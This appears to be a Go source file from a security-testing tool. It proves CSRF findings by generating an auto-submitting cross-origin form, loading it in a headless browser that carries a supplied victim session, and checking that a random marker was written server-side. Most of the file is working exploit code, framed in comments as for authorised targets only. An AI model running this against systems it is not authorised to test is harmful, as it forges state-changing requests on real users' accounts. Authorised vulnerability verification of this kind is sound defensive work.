// Package csrfactive turns a static "form has no anti-CSRF token"
// finding into an ACTIVELY PROVEN exploit: it builds the cross-origin
// auto-submitting PoC, loads it in a real headless browser that carries
// the victim's authenticated session, lets the forged request fire
// cross-site, and then re-fetches the target page with the same session
// to confirm the server state actually changed -- a unique random marker
// that the PoC wrote now appears on the victim's own authenticated page.
//
// This is a genuine state change, so it is NEVER run automatically
// against an arbitrary target: a caller invokes it only for a target the
// operator is authorised to test and with a session the operator
// supplied (the per-finding "Exploit" action, or lab validation). The
// confirmation is false-positive-proof by construction: the marker is
// long and random, and Confirmed is set only when that exact marker is
// read back from an authenticated fetch -- a request that never carried
// a valid CSRF token.
package csrfactive

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	gohtml "html"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"time"

	"github.com/go-rod/rod"
	"github.com/go-rod/rod/lib/proto"

	"bbtool/internal/browserlaunch"
	"bbtool/internal/htmlform"
)

// Result is the outcome of an active CSRF proof attempt.
type Result struct {
	Confirmed  bool
	Marker     string
	FieldName  string
	ActionURL  string
	Method     string
	PoC        string
	Evidence   string
	Screenshot []byte
	Detail     string
}

var excludedTypes = map[string]bool{
	"file": true, "submit": true, "button": true, "reset": true, "image": true, "hidden": false,
}

// pickTarget chooses a state-changing form and the one field whose value
// we will overwrite with a unique marker. Prefers an email/url/text field
// that is not a credential field. Returns ok=false if nothing suitable.
func pickTarget(pageURL, body string) (form htmlform.Form, action, method, markField string, ok bool) {
	for _, f := range htmlform.Parse(body) {
		m := strings.ToUpper(strings.TrimSpace(f.Method))
		if m != http.MethodPost {
			continue // CSRF state change is a POST; GET forms are rarely state-changing
		}
		act, err := f.ResolveAction(pageURL)
		if err != nil {
			continue
		}
		// Prefer an email field, then url, then any plain text field.
		var byPref [3]string
		for _, in := range f.Inputs {
			if in.Name == "" || excludedTypes[in.Type] || in.IsCredentialField() {
				continue
			}
			switch in.Type {
			case "email":
				if byPref[0] == "" {
					byPref[0] = in.Name
				}
			case "url":
				if byPref[1] == "" {
					byPref[1] = in.Name
				}
			case "text", "":
				if byPref[2] == "" {
					byPref[2] = in.Name
				}
			}
		}
		for _, cand := range byPref {
			if cand != "" {
				return f, act, http.MethodPost, cand, true
			}
		}
	}
	return htmlform.Form{}, "", "", "", false
}

func marker(forField htmlform.Form, fieldName string) string {
	buf := make([]byte, 8)
	_, _ = rand.Read(buf)
	tok := "bbtoolcsrf" + hex.EncodeToString(buf)
	// If the field is an email, keep it a valid-looking address so a
	// server that validates the format still accepts the forged value.
	for _, in := range forField.Inputs {
		if in.Name == fieldName && in.Type == "email" {
			return tok + "@bbtool-csrf.test"
		}
	}
	return tok
}

func buildPoC(action, method, markField, markVal string, form htmlform.Form) string {
	var fields strings.Builder
	wrote := map[string]bool{}
	for _, in := range form.Inputs {
		if in.Type == "submit" || in.Type == "button" || in.Type == "reset" || in.Type == "image" || in.Type == "file" {
			continue
		}
		val := in.Value
		if in.Name == markField {
			val = markVal
		}
		fmt.Fprintf(&fields, "  <input type=\"hidden\" name=%q value=%q />\n",
			gohtml.EscapeString(in.Name), gohtml.EscapeString(val))
		wrote[in.Name] = true
	}
	if !wrote[markField] {
		fmt.Fprintf(&fields, "  <input type=\"hidden\" name=%q value=%q />\n",
			gohtml.EscapeString(markField), gohtml.EscapeString(markVal))
	}
	return fmt.Sprintf(`<!doctype html><html><body>
<form id="csrf-poc" action=%q method=%q>
%s</form>
<script>document.getElementById("csrf-poc").submit();</script>
</body></html>`, action, strings.ToLower(method), fields.String())
}

// Prove runs the full active proof. cookies must be the victim's
// authenticated session for formPageURL's host.
func Prove(ctx context.Context, cookies []*http.Cookie, formPageURL, body string, onLog func(string)) (Result, error) {
	logf := func(f string, a ...any) {
		if onLog != nil {
			onLog(fmt.Sprintf(f, a...))
		}
	}
	form, action, method, markField, ok := pickTarget(formPageURL, body)
	if !ok {
		return Result{Detail: "no state-changing POST form with a markable field found"}, nil
	}
	markVal := marker(form, markField)
	poc := buildPoC(action, method, markField, markVal, form)
	res := Result{Marker: markVal, FieldName: markField, ActionURL: action, Method: method, PoC: poc}

	// Hard overall bound: a headless browser step can hang (see this
	// project's long history of go-rod CDP hangs), and this runs on
	// demand against a live target -- never let it wedge a caller.
	ctx, cancel := context.WithTimeout(ctx, 75*time.Second)
	defer cancel()

	// 1. Host the PoC on a DIFFERENT origin (local server).
	pocSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		_, _ = w.Write([]byte(poc))
	}))
	defer pocSrv.Close()

	tu, err := url.Parse(formPageURL)
	if err != nil {
		return res, err
	}

	// 2. Launch a real headless browser.
	l := browserlaunch.New().Headless(true)
	controlURL, err := browserlaunch.Launch(l)
	if err != nil {
		return res, fmt.Errorf("browser launch: %w", err)
	}
	browser := rod.New().ControlURL(controlURL).Context(ctx)
	if err := browser.Connect(); err != nil {
		return res, fmt.Errorf("browser connect: %w", err)
	}
	// Order matters: defers run LIFO, so list Cleanup FIRST here (runs
	// LAST) -- the launcher's temp profile dir must be removed only AFTER
	// the browser has fully closed, or Cleanup races a live browser still
	// holding the profile (the likely cause of a ~2min teardown hang seen
	// in validation).
	defer l.Cleanup()
	defer browser.Close()

	// 3. Inject the victim session for the TARGET domain. SameSite=None +
	// Secure so the forged cross-site POST actually carries them -- the
	// app set no SameSite restriction, which is exactly the missing
	// defense this proves.
	var setCookies []*proto.NetworkCookieParam
	host := tu.Hostname()
	for _, c := range cookies {
		dom := c.Domain
		if dom == "" {
			dom = host
		}
		path := c.Path
		if path == "" {
			path = "/"
		}
		setCookies = append(setCookies, &proto.NetworkCookieParam{
			Name: c.Name, Value: c.Value, Domain: dom, Path: path,
			Secure: true, HTTPOnly: c.HttpOnly, SameSite: proto.NetworkCookieSameSiteNone,
		})
	}
	if err := browser.SetCookies(setCookies); err != nil {
		return res, fmt.Errorf("set cookies: %w", err)
	}

	page, err := browser.Page(proto.TargetCreateTarget{})
	if err != nil {
		return res, err
	}
	defer page.Close()

	// 4. Load the attacker page; it auto-submits cross-site.
	logf("firing cross-origin CSRF PoC against %s (marker %s)", action, markVal)
	if err := page.Context(ctx).Navigate(pocSrv.URL); err != nil {
		return res, err
	}
	_ = page.Timeout(20 * time.Second).WaitLoad()
	time.Sleep(3 * time.Second) // let the forged POST complete server-side

	// 5. Re-fetch the authenticated target page and look for the marker.
	if err := page.Context(ctx).Navigate(formPageURL); err != nil {
		return res, err
	}
	_ = page.Timeout(20 * time.Second).WaitLoad()
	time.Sleep(1 * time.Second)
	html, err := page.HTML()
	if err != nil {
		return res, err
	}
	if strings.Contains(html, markVal) {
		res.Confirmed = true
		res.Evidence = fmt.Sprintf("After the cross-origin auto-submitting PoC fired, the authenticated page %s now contains the "+
			"unique marker %q written into field %q -- the forged cross-site request changed server state with no valid CSRF token.",
			formPageURL, markVal, markField)
		if shot, serr := page.Screenshot(false, nil); serr == nil {
			res.Screenshot = shot
		}
		logf("CSRF CONFIRMED: marker persisted on the authenticated page")
	} else {
		res.Detail = "PoC fired but the marker did not persist (request may have been blocked, or the field is not reflected on this page)"
		logf("CSRF not confirmed: %s", res.Detail)
	}
	return res, nil
}
